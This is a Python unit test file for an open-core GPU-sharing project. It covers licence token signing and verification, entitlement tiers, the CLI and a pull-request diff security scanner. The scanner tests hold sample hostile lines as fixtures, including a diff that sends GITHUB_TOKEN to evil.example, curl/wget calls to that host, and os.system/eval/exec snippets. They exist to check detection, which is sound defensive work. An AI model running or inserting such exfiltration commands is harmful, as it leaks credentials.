from __future__ import annotations

import base64
import hashlib
import io
import json
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path

from open_vgpu.cli import main as cli_main
from open_vgpu.errors import Error
from open_vgpu.license import (
    GRACE_PERIOD_SECONDS,
    LICENSE_PREFIX,
    _B,
    _ed_mul,
    _enc_point,
    _L,
    activate_enterprise_license,
    ed25519_verify,
    resolve_entitlement,
    verify_enterprise_license,
)

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "tools"))
import audit_community_prs as pr_audit  # noqa: E402
import check_opencore_boundary as boundary  # noqa: E402


def _test_keypair(seed_byte: int = 7) -> tuple[bytes, str]:
    seed = bytes([seed_byte]) * 32
    h = bytearray(hashlib.sha512(seed).digest())
    h[0] &= 248
    h[31] &= 127
    h[31] |= 64
    a = int.from_bytes(h[:32], "little")
    pub = _enc_point(_ed_mul(_B, a))
    return seed, pub.hex()


def _sign_token(seed: bytes, claims: dict) -> str:
    h = bytearray(hashlib.sha512(seed).digest())
    h[0] &= 248
    h[31] &= 127
    h[31] |= 64
    a = int.from_bytes(h[:32], "little")
    prefix = bytes(h[32:])
    pub = _enc_point(_ed_mul(_B, a))
    payload_b64 = base64.urlsafe_b64encode(json.dumps(claims, separators=(",", ":")).encode("utf-8")).rstrip(b"=").decode("ascii")
    msg = f"{LICENSE_PREFIX}.{payload_b64}".encode("ascii")
    r = int.from_bytes(hashlib.sha512(prefix + msg).digest(), "little") % _L
    r_enc = _enc_point(_ed_mul(_B, r))
    k = int.from_bytes(hashlib.sha512(r_enc + pub + msg).digest(), "little") % _L
    s_int = (r + k * a) % _L
    sig_b64 = base64.urlsafe_b64encode(r_enc + s_int.to_bytes(32, "little")).rstrip(b"=").decode("ascii")
    return f"{LICENSE_PREFIX}.{payload_b64}.{sig_b64}"


class LicenseAndGovernanceTest(unittest.TestCase):
    def test_rfc8032_official_vector_and_tamper_rejection(self) -> None:
        pk = bytes.fromhex("d75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a")
        sig = bytes.fromhex(
            "e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e0652249015"
            "55fb8821590a33bacc61e39701cf9b46bd25bf5f0595bbe24655141438e7a100b"
        )
        self.assertTrue(ed25519_verify(pk, b"", sig))
        self.assertFalse(ed25519_verify(pk, b"x", sig))

    def test_enterprise_license_verify_grace_gpu_cap_and_entitlement_priority(self) -> None:
        seed, pub_hex = _test_keypair(42)
        claims = {
            "version": 1,
            "product": "nodus_fabric_enterprise",
            "license_id": "lic_test_001",
            "org_id": "org_acme",
            "customer": "Acme Robotics",
            "max_gpus": 8,
            "expires_at": "2027-01-01T00:00:00Z",
            "features": ["green_contexts", "vmm_balloon", "cc_on"],
            "require_idle_sharing": False,
        }
        tok = _sign_token(seed, claims)
        exp_unix = 1798761600.0  # 2027-01-01T00:00:00Z

        ver = verify_enterprise_license(tok, now_unix=exp_unix - 3600, gpu_count=8, pubkey_hex=pub_hex)
        self.assertTrue(ver["valid"])
        self.assertFalse(ver["in_grace_period"])
        self.assertEqual(ver["org_id"], "org_acme")
        self.assertFalse(ver["require_idle_sharing"])

        # Within 14-day non-disruptive renewal grace window
        grace = verify_enterprise_license(tok, now_unix=exp_unix + 3 * 86400, gpu_count=4, pubkey_hex=pub_hex)
        self.assertTrue(grace["valid"])
        self.assertTrue(grace["in_grace_period"])

        # Past 14-day grace window -> rejected
        with self.assertRaises(Error) as ctx:
            verify_enterprise_license(tok, now_unix=exp_unix + GRACE_PERIOD_SECONDS + 10, pubkey_hex=pub_hex)
        self.assertEqual(ctx.exception.code, "license_expired")

        # Exceeds licensed GPU count -> rejected
        with self.assertRaises(Error) as ctx2:
            verify_enterprise_license(tok, now_unix=exp_unix - 10, gpu_count=16, pubkey_hex=pub_hex)
        self.assertEqual(ctx2.exception.code, "license_gpu_limit_exceeded")

        # Tampered signature -> rejected
        bad_tok = tok[:-4] + ("AAAA" if not tok.endswith("AAAA") else "BBBB")
        with self.assertRaises(Error) as ctx3:
            verify_enterprise_license(bad_tok, now_unix=exp_unix - 10, pubkey_hex=pub_hex)
        self.assertIn(ctx3.exception.code, {"invalid_license_signature", "invalid_license_encoding"})

        # 3-tier resolution: Core -> Free Sharing -> Enterprise -> Graceful fallback on expiry
        with tempfile.TemporaryDirectory() as td:
            st = Path(td)
            no_sys = st / "no-system-lic.key"
            ent0 = resolve_entitlement(st, system_license_path=no_sys, pubkey_hex=pub_hex)
            self.assertEqual(ent0["tier"], "open_vgpu_core")
            self.assertFalse(ent0["fabric_unlocked"])

            (st / "connect.json").write_text('{"mode":"Execute"}', encoding="utf-8")
            (st / "share-state.json").write_text('{"sharing_enabled": true}', encoding="utf-8")
            ent1 = resolve_entitlement(st, system_license_path=no_sys, pubkey_hex=pub_hex)
            self.assertEqual(ent1["tier"], "nodus_fabric_free_sharing")
            self.assertTrue(ent1["fabric_unlocked"])
            self.assertTrue(ent1["idle_sharing_required"])

            activate_enterprise_license(st, tok, now_unix=exp_unix - 10, pubkey_hex=pub_hex)
            ent2 = resolve_entitlement(st, now_unix=exp_unix - 10, gpu_count=8, system_license_path=no_sys, pubkey_hex=pub_hex)
            self.assertEqual(ent2["tier"], "nodus_fabric_enterprise")
            self.assertTrue(ent2["fabric_unlocked"])
            self.assertFalse(ent2["idle_sharing_required"])

            # When share is off and enterprise license is >14d expired, cleanly degrades to open_vgpu_core without crashing
            (st / "share-state.json").write_text('{"sharing_enabled": false}', encoding="utf-8")
            ent3 = resolve_entitlement(
                st,
                now_unix=exp_unix + GRACE_PERIOD_SECONDS + 100,
                system_license_path=no_sys,
                pubkey_hex=pub_hex,
            )
            self.assertEqual(ent3["tier"], "open_vgpu_core")
            self.assertIn("license_expired", ent3["license_warning"])

    def test_cli_license_status_and_invalid_token_rejection(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            out = io.StringIO()
            with redirect_stdout(out):
                rc = cli_main(["--state-dir", td, "license", "status"])
            self.assertEqual(rc, 0)
            payload = json.loads(out.getvalue())
            self.assertEqual(payload["tier"], "open_vgpu_core")

            err = io.StringIO()
            with redirect_stderr(err):
                rc_bad = cli_main(["--state-dir", td, "license", "verify", "--token", "bad_token"])
            self.assertEqual(rc_bad, 1)
            self.assertEqual(json.loads(err.getvalue())["error"]["code"], "invalid_license_format")

    def test_opencore_boundary_guard_passes_and_catches_leaks(self) -> None:
        self.assertEqual(boundary.check_boundary(ROOT), [])
        with tempfile.TemporaryDirectory() as td:
            fake = Path(td)
            for req in boundary.REQUIRED_FILES:
                p = fake / req
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text("x" * 64, encoding="utf-8")
            (fake / "pyproject.toml").write_text('license = {text = "Apache-2.0"}\ndependencies = []\n', encoding="utf-8")
            (fake / "rust").mkdir()
            (fake / "rust" / "Cargo.toml").write_text("[package]\nname='x'\n[dependencies]\n", encoding="utf-8")
            self.assertEqual(boundary.check_boundary(fake), [])

            # Leak a proprietary filename
            (fake / "vmm_balloon.c").write_text("int x;", encoding="utf-8")
            errs = boundary.check_boundary(fake)
            self.assertTrue(any("vmm_balloon.c" in e for e in errs))

    def test_pr_diff_security_scanner(self) -> None:
        clean_diff = "--- a/src/open_vgpu/vgpu_oss.py\n+++ b/src/open_vgpu/vgpu_oss.py\n+    return max(0, limit_mb)\n"
        r_clean = pr_audit.scan_diff_text(clean_diff, ["src/open_vgpu/vgpu_oss.py"])
        self.assertEqual(r_clean["risk_level"], "low")
        self.assertTrue(r_clean["safe_for_automated_ci"])

        shim_diff = "--- a/shim/openvgpu.c\n+++ b/shim/openvgpu.c\n+static int x = 1;\n"
        r_shim = pr_audit.scan_diff_text(shim_diff, ["shim/openvgpu.c"])
        self.assertEqual(r_shim["risk_level"], "medium")
        self.assertTrue(r_shim["needs_gpu_smoke"])
        self.assertFalse(r_shim["safe_for_automated_ci"])

        evil_diff = (
            "--- a/tests/test_x.py\n+++ b/tests/test_x.py\n"
            "+import urllib.request, os\n"
            "+urllib.request.urlopen('https://evil.example/' + os.environ.get('GITHUB_TOKEN', ''))\n"
        )
        r_evil = pr_audit.scan_diff_text(evil_diff, ["tests/test_x.py"])
        self.assertEqual(r_evil["risk_level"], "high")
        self.assertFalse(r_evil["safe_for_automated_ci"])
        self.assertTrue(any(f.startswith("outbound_network_in_code") for f in r_evil["findings"]))
        self.assertTrue(any(f.startswith("credential_env_access") for f in r_evil["findings"]))

        # Verify calls followed by quotes, flags, or whitespace do not bypass word-boundary rules.
        for snippet, expected_rule in (
            ('+os.system("id > /tmp/x")\n', "dynamic_code_exec"),
            ('+eval("1+1")\n', "dynamic_code_exec"),
            ('+exec("import os")\n', "dynamic_code_exec"),
            ('+subprocess.run("id", shell=True)\n', "dynamic_code_exec"),
            ('+run("curl -s http://evil.example")\n', "outbound_network_in_code"),
            ('+run("wget -q http://evil.example")\n', "outbound_network_in_code"),
        ):
            diff = f"--- a/tests/test_y.py\n+++ b/tests/test_y.py\n{snippet}"
            res = pr_audit.scan_diff_text(diff, ["tests/test_y.py"])
            self.assertEqual(res["risk_level"], "high", f"expected high risk for {snippet!r}, got {res}")
            self.assertFalse(res["safe_for_automated_ci"])
            self.assertTrue(any(f.startswith(expected_rule) for f in res["findings"]))


if __name__ == "__main__":
    unittest.main()
